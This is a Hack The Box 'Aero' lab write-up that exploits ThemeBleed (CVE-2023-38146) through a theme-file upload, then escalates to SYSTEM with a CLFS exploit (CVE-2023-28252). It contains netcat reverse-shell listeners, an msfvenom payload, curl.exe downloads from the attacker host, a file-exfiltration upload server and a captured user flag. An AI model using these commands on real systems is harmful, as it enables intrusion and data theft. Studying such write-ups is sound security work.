# Aero-HTB

Innitial nmap report:
````
Starting Nmap 7.991 ( https://nmap.org ) at 2026-12-01 09:52 -0300
Nmap scan report for 10.129.229.128
Host is up (0.24s latency).

PORT   STATE SERVICE VERSION
80/tcp open  http    Microsoft IIS httpd 10.0
|_http-title: Aero Theme Hub
|_http-server-header: Microsoft-IIS/10.0
Warning: OSScan results may be unreliable because we could not find at least 1 open and 1 closed port
Device type: general purpose
Running (JUST GUESSING): Microsoft Windows 10|11|2008|7 (91%)
OS CPE: cpe:/o:microsoft:windows_10 cpe:/o:microsoft:windows_11 cpe:/o:microsoft:windows_server_2008:r2 cpe:/o:microsoft:windows_7
Aggressive OS guesses: Microsoft Windows 10 1703 or Windows 11 21H2 - 23H2 (91%), Microsoft Windows 11 24H2 (88%), Microsoft Windows 11 21H2 (88%), Microsoft Windows 7 or Windows Server 2008 R2 (85%)
No exact OS matches for host (test conditions non-ideal).
Network Distance: 2 hops
Service Info: OS: Windows; CPE: cpe:/o:microsoft:windows

TRACEROUTE (using port 80/tcp)
HOP RTT       ADDRESS
1   157.47 ms 10.10.16.1
2   315.29 ms 10.129.229.128

OS and Service detection performed. Please report any incorrect results at https://nmap.org/submit/ .
Nmap done: 1 IP address (1 host up) scanned in 22.82 seconds
````

There is only por 80 open, so that means that there is only one http webservice rolling, let's check it out:

<img width="1437" height="722" alt="image" src="https://github.com/user-attachments/assets/057aa619-e60e-46c7-9be2-5f5f012d9621" />

That is pretty self explanatory. This is a soon to be repository for windows themes. The important part is here:

<img width="1102" height="722" alt="image" src="https://github.com/user-attachments/assets/a7aeb866-9ab4-414c-94d7-240c902bdf7c" />

We can upload files to the webserver right this way. I dug around and found that it accepts .theme and .themepack files. I googled "windows 11 .theme cve" and found this: https://github.com/Jnnshschl/CVE-2023-38146. In here there is a python script that automates most of the hard work for us, we just need to install the required dependecies.

First, download the github repo:
````
git clone https://github.com/Jnnshschl/CVE-2023-38146.git
````
Move into it:
````
cd CVE-2023-38146
````
Then make a venv:
````
python -m venv .
````
Activate it:
````
source venv/bin/activate
````
Next install the requirements:
````
pip install -r requirements.txt
````
Once that's finished:
````
sudo apt update
sudo apt install g++-mingw-w64-x86-64
sudo apt install g++-mingw-w64-x86-64-posix
````
The last step is to check witch python is going to execute the PoC.
````
which python
which pip
````
Since the SMB listener binds to port 445, we need to execute the PoC with sudo. But the python that executes MUST be the python that the venv uses, so make sure of that.
Now execute the PoC:
````
sudo python themebleed.py -r <your-ip> -p <desired-port>
[sudo] password for spaz: 
2026-12-02 18:54:22,336 INFO> ThemeBleed CVE-2023-38146 PoC [https://github.com/Jnnshschl]
2026-12-02 18:54:22,336 INFO> Credits to -> https://github.com/gabe-k/themebleed, impacket and cabarchive

2026-12-02 18:54:24,476 INFO> Compiled DLL: "./tb/Aero.msstyles_vrf_evil.dll"
2026-12-02 18:54:24,479 INFO> Theme generated: "evil_theme.theme"
2026-12-02 18:54:24,480 INFO> Themepack generated: "evil_theme.themepack"

2026-12-02 18:54:24,480 INFO> Remember to start netcat: rlwrap -cAr nc -lvnp 8888
2026-12-02 18:54:24,480 INFO> Starting SMB server: 10.10.17.219:445

2026-12-02 18:54:24,482 INFO> Config file parsed
2026-12-02 18:54:24,483 DEBUG> Callback added for UUID 4B324FC8-1670-01D3-1278-5A47BF6EE188 V:3.0
2026-12-02 18:54:24,483 DEBUG> Callback added for UUID 6BFFD098-A112-3610-9833-46C3F87E345A V:1.0
2026-12-02 18:54:24,484 INFO> Config file parsed
2026-12-02 18:54:24,484 INFO> Config file parsed
````

Good. Open a new shell and start a nc listener:
````
rlwrap -cAr nc -lvnp 8888
````

Now we go back to the webpage and upload the file that'll force windows eleven to download the reverse shell:

<img width="1737" height="292" alt="image" src="https://github.com/user-attachments/assets/225281fb-8734-4f02-9ac0-877ac496feba" />

Upload succeeds:

<img width="796" height="206" alt="image" src="https://github.com/user-attachments/assets/1c2f1843-35f1-47ba-8ff4-145b510f23e0" />

Almost immediately we have confirmation of the download:

<img width="1910" height="753" alt="image" src="https://github.com/user-attachments/assets/1933cc08-1d4b-4bc4-a446-ebdfbaf72c51" />

And we have reverse shell as sam:

````
└─$ rlwrap -cAr nc -lvnp 8888
listening on [any] 8888 ...
connect to [10.10.17.219] from (UNKNOWN) [10.129.229.128] 63383
Windows PowerShell
Copyright (C) Microsoft Corporation. All rights reserved.

Install the latest PowerShell for new features and improvements! https://aka.ms/PSWindows

PS C:\Windows\system32> whoami
whoami
aero\sam.emerson
PS C:\Windows\system32> type \users\sam.emerson\desktop\user.txt
type \users\sam.emerson\desktop\user.txt
65b3f997c2a224651ea48154a1923343
PS C:\Windows\system32> 
````

From here on out is smooth sailing. While ennumerating the target machine as Sam, we find something very insteresting inside sam's documents:
````
PS C:\users\sam.emerson\documents> gci -Force
gci -Force


    Directory: C:\users\sam.emerson\documents


Mode                 LastWriteTime         Length Name                                                                 
----                 -------------         ------ ----                                                                 
d--hsl         9/18/2023   1:11 PM                My Music                                                             
d--hsl         9/18/2023   1:11 PM                My Pictures                                                          
d--hsl         9/18/2023   1:11 PM                My Videos                                                            
-a----         9/21/2023   9:18 AM          14158 CVE-2023-28252_Summary.pdf                                           
-a-hs-         9/18/2023   1:12 PM            402 desktop.ini                                                          
-a----         9/26/2023   1:06 PM           1113 watchdog.ps1                                                         
````

This CVE code refers to this here: https://msrc.microsoft.com/update-guide/vulnerability/CVE-2023-28252 a privilege escalation vulnanerability that has long since beem patched. Let's see what this .pdf says. First create a python file named "upload_server.py" with the following contents:
````
from http.server import HTTPServer, BaseHTTPRequestHandler
from pathlib import Path

class UploadHandler(BaseHTTPRequestHandler):
    def do_POST(self):
        length = int(self.headers['Content-Length'])
        filename = Path(self.path).name

        data = self.rfile.read(length)
        Path(filename).write_bytes(data)

        self.send_response(200)
        self.end_headers()
        self.wfile.write(b"Upload successful")

        print(f"Received: {filename} ({length} bytes)")

HTTPServer(("0.0.0.0", 8000), UploadHandler).serve_forever()
````
This is a simple python server tha'll allow us to receive something from the target. Send a POST request with the .pdf file:
````
Invoke-WebRequest -Uri http://<your-ip>:8000/CVE-2023-28252_Summary.pdf -Method POST -InFile C:\Users\sam.emerson\documents\CVE-2023-28252_Summary.pdf
````
See that we got the file:
````
└─$ python upload_server.py                      
10.129.229.128 - - [03/Dec/2026 09:27:16] "POST /CVE-2023-28252_Summary.pdf HTTP/1.1" 200 -
Received: CVE-2023-28252_Summary.pdf (14158 bytes)
10.129.229.128 - - [03/Dec/2026 09:27:49] "POST /watchdog.ps1 HTTP/1.1" 200 -
Received: watchdog.ps1 (1113 bytes)
````

Inside it is a brief summary of the CVE that connects it to a hansomware group that was very active at the time:

<img width="1572" height="716" alt="image" src="https://github.com/user-attachments/assets/83df5e54-c60d-4640-90b1-fa72b73256c6" />

"Immediate Patching: We strongly recommend applying the security patch released by Microsoft for CVE-2023-28252 as soon as possible to mitigate the risk associated with this vulnerability. Failing to do so could leave our servers exposed to potential exploitation."

Ok, they must surely have patched this. Right? To check type systeminfo at the sam.emerson shell:
````
Hotfix(s):                 N/A

````
Oh no... Oh well, that means that it's a clear path from here on. I googled CVE-2023-28252 PoC and found this https://github.com/bkstephen/Compiled-PoC-Binary-For-CVE-2023-28252.
Clone that to your machine and navigate to where the binary is:
````
cd Compiled-PoC-Binary-For-CVE-2023-28252/x64/Release
````
Now we'll create a reverse shell with meterpreter:
````
msfvenom -a x86 -p windows/shell_reverse_tcp LHOST=<your-ip> LPORT=9001 -f exe -o payload.exe
[-] No platform was selected, choosing Msf::Module::Platform::Windows from the payload
No encoder specified, outputting raw payload
Payload size: 324 bytes
Final size of exe file: 7168 bytes
Saved as: payload.exe
````

Now, we start a python serer to uplaod the PoC and the payload to the target:
````
python -m http-server
````
From sam's shell send the get requests with curl.exe:
````
curl.exe -o clfs_eop.exe http://<your-ip>:8000/clfs_eop.exe
````
And also for the payload:
````
curl.exe -o payload.exe http://<your-ip>:8000/payload.exe
````
As you can see it succeeded:
````
PS C:\users\sam.emerson\documents> dir
dir


    Directory: C:\users\sam.emerson\documents


Mode                 LastWriteTime         Length Name                                                                 
----                 -------------         ------ ----                                                                 
-a----         12/3/2026   5:21 AM         351232 clfd_eop.exe                                                         
-a----         9/21/2023   9:18 AM          14158 CVE-2023-28252_Summary.pdf                                           
-a----         12/3/2026   5:32 AM           7168 payload.exe                                                          
-a----         9/26/2023   1:06 PM           1113 watchdog.ps1   
````
Start a listener at the port you chose:
````
nc -lnvp 9001
````

Now just exec the PoC passing the payload to it:
````
PS C:\users\sam.emerson\documents> .\clfd_eop.exe payload.exe
.\clfd_eop.exe payload.exe
[+] Incorrect number of arguments ... using default value 1208 and flag 1 for w11 and w10


ARGUMENTS
[+] TOKEN OFFSET 4b8
[+] FLAG 1


VIRTUAL ADDRESSES AND OFFSETS
[+] NtFsControlFile Address --> 00007FFD3C944240
[+] pool NpAt VirtualAddress -->FFFFC90CB83FF000
[+] MY EPROCESSS FFFFA68114C300C0
[+] SYSTEM EPROCESSS FFFFA6810F4EF040
[+] _ETHREAD ADDRESS FFFFA68112E41080
[+] PREVIOUS MODE ADDRESS FFFFA68112E412B2
[+] Offset ClfsEarlierLsn --------------------------> 0000000000013220
[+] Offset ClfsMgmtDeregisterManagedClient --------------------------> 000000000002BFB0
[+] Kernel ClfsEarlierLsn --------------------------> FFFFF80758613220
[+] Kernel ClfsMgmtDeregisterManagedClient --------------------------> FFFFF8075862BFB0
[+] Offset RtlClearBit --------------------------> 0000000000343010
[+] Offset PoFxProcessorNotification --------------------------> 00000000003DBD00
[+] Offset SeSetAccessStateGenericMapping --------------------------> 00000000009C87B0
[+] Kernel RtlClearBit --------------------------> FFFFF80754F43010
[+] Kernel SeSetAccessStateGenericMapping --------------------------> FFFFF807555C87B0

[+] Kernel PoFxProcessorNotification --------------------------> FFFFF80754FDBD00


PATHS
[+] Folder Public Path = C:\Users\Public
[+] Base log file name path= LOG:C:\Users\Public\96
[+] Base file path = C:\Users\Public\96.blf
[+] Container file name path = C:\Users\Public\.p_96
Last kernel CLFS address = FFFFC90CB1EB7000
numero de tags CLFS founded 9

Last kernel CLFS address = FFFFC90CBB4EE000
numero de tags CLFS founded 1

[+] Log file handle: 0000000000000104
[+] Pool CLFS kernel address: FFFFC90CBB4EE000

number of pipes created =5000

number of pipes created =4000
TRIGGER START
System_token_value: 4141414141414141
TRYING AGAIN
TRIGGER START
System_token_value: FFFFC90CB18654FE
SYSTEM TOKEN CAPTURED
Closing Handle
ACTUAL USER=SYSTEM
````

And get shell as system:

````
└─$ nc -lvnp 9001                             
listening on [any] 9001 ...
connect to [10.10.17.219] from (UNKNOWN) [10.129.229.128] 63388
Microsoft Windows [Version 10.0.22000.1761]
(c) Microsoft Corporation. All rights reserved.

C:\users\sam.emerson\documents>whoami
whoami
nt authority\system
````
